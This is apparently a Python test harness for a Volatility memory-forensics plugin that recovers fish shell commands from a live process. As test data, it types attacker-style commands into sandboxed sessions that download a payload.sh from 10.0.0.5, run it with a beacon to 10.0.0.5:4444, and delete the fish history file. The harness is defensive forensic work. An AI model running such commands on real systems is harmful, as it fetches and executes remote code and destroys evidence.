"""Runs the real Fish plugin class through Volatility's renderer against a live fish.

Kernel objects (task_struct, mm_struct, vm_area_struct) are replaced with small
stand-ins that expose the same methods the plugin calls, backed by
/proc/<pid>/maps and /proc/<pid>/mem. Everything else -- the plugin's
_collect_regions(), _generator(), TreeGrid columns, timestamp conversion and
Volatility's text renderer -- is the real code.

Usage: python3 volatility_glue_test.py <path-to-fish>
"""
import os
import shutil
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
sys.path.insert(0, os.path.dirname(__file__))
import fish as P  # noqa: E402
import live_fish_test as T  # noqa: E402
from volatility3.cli import text_renderer  # noqa: E402
from volatility3.framework import renderers  # noqa: E402


class ProcMemLayer:
    def __init__(self, pid):
        self.f = open(f"/proc/{pid}/mem", "rb", 0)

    def read(self, offset, length, pad=False):
        try:
            self.f.seek(offset)
            data = self.f.read(length)
        except OSError:
            data = b""
        return data.ljust(length, b"\x00") if pad else data


class FakeVma:
    def __init__(self, start, end, perms, name, inode):
        self.vm_start, self.vm_end = start, end
        self._perms, self._name = perms, name
        self.vm_file = 0 if inode == "0" else 0xFFFF888000000000

    def get_protection(self):
        return self._perms[:3]

    def get_name(self, context, task):
        return self._name


class FakeMm:
    def __init__(self, pid):
        self.pid = pid

    def get_vma_iter(self):
        with open(f"/proc/{self.pid}/maps") as maps:
            for line in maps:
                parts = line.split(maxsplit=5)
                start, end = (int(x, 16) for x in parts[0].split("-"))
                name = parts[5].strip() if len(parts) > 5 else "Anonymous Mapping"
                if name.startswith("[v"):
                    continue
                yield FakeVma(start, end, parts[1], name, parts[4])


class FakeTask:
    def __init__(self, pid, comm, context):
        self.pid, self.comm, self.mm = pid, comm, FakeMm(pid)
        self._context = context

    def add_process_layer(self):
        name = f"proc_{self.pid}"
        self._context.layers[name] = ProcMemLayer(self.pid)
        return name


class FakeContext:
    def __init__(self):
        self.layers = {}


class HarnessFish(P.Fish):
    """The real plugin, with the configuration machinery bypassed."""

    def __init__(self, config):
        self._fake_context = FakeContext()
        self._fake_config = config

    @property
    def context(self):
        return self._fake_context

    @property
    def config(self):
        return self._fake_config


def main():
    fishbin = sys.argv[1]
    home, env = T.sandbox()

    # previous session -> history file on disk
    pid1, fd1 = T.spawn_fish(fishbin, [fishbin, "-i"], env)
    for c in ["sudo dnf install -y nmap", "curl -O http://10.0.0.5/payload.sh"]:
        os.write(fd1, c.encode() + b"\r")
        T.drain(fd1, 1.2)
    os.write(fd1, b"exit\r")
    T.drain(fd1, 1)
    os.waitpid(pid1, 0)

    # live session at acquisition time
    pid, fd = T.spawn_fish(fishbin, [fishbin, "-i"], env)
    os.write(fd, b"\x1b[A\x03")
    T.drain(fd, 0.5)
    for c in ["chmod +x payload.sh", "./payload.sh --beacon 10.0.0.5:4444", "rm ~/.local/share/fish/fish_history"]:
        os.write(fd, c.encode() + b"\r")
        T.drain(fd, 1.2)

    # unrelated process that must be skipped
    plugin = HarnessFish({"no-yaml": False, "no-items": False, "max-region-mb": 256})
    P.utility.array_to_string = lambda comm, *a, **k: comm  # FakeTask.comm is already a str
    tasks = [FakeTask(os.getpid(), "python3", plugin.context), FakeTask(pid, "fish", plugin.context)]

    grid = renderers.TreeGrid(
        [
            ("PID", int),
            ("Process", str),
            ("CommandTime", P.datetime.datetime),
            ("Command", str),
            ("Technique", str),
            ("InHistoryFile", str),
            ("Address", P.format_hints.Hex),
        ],
        plugin._generator(tasks),
    )
    print(f"$ vol -f <image> linux.fish      (simulated; fish {fishbin})")
    text_renderer.PrettyTextRenderer().render(grid)

    os.kill(pid, 9)
    os.waitpid(pid, 0)
    shutil.rmtree(home, ignore_errors=True)


if __name__ == "__main__":
    main()
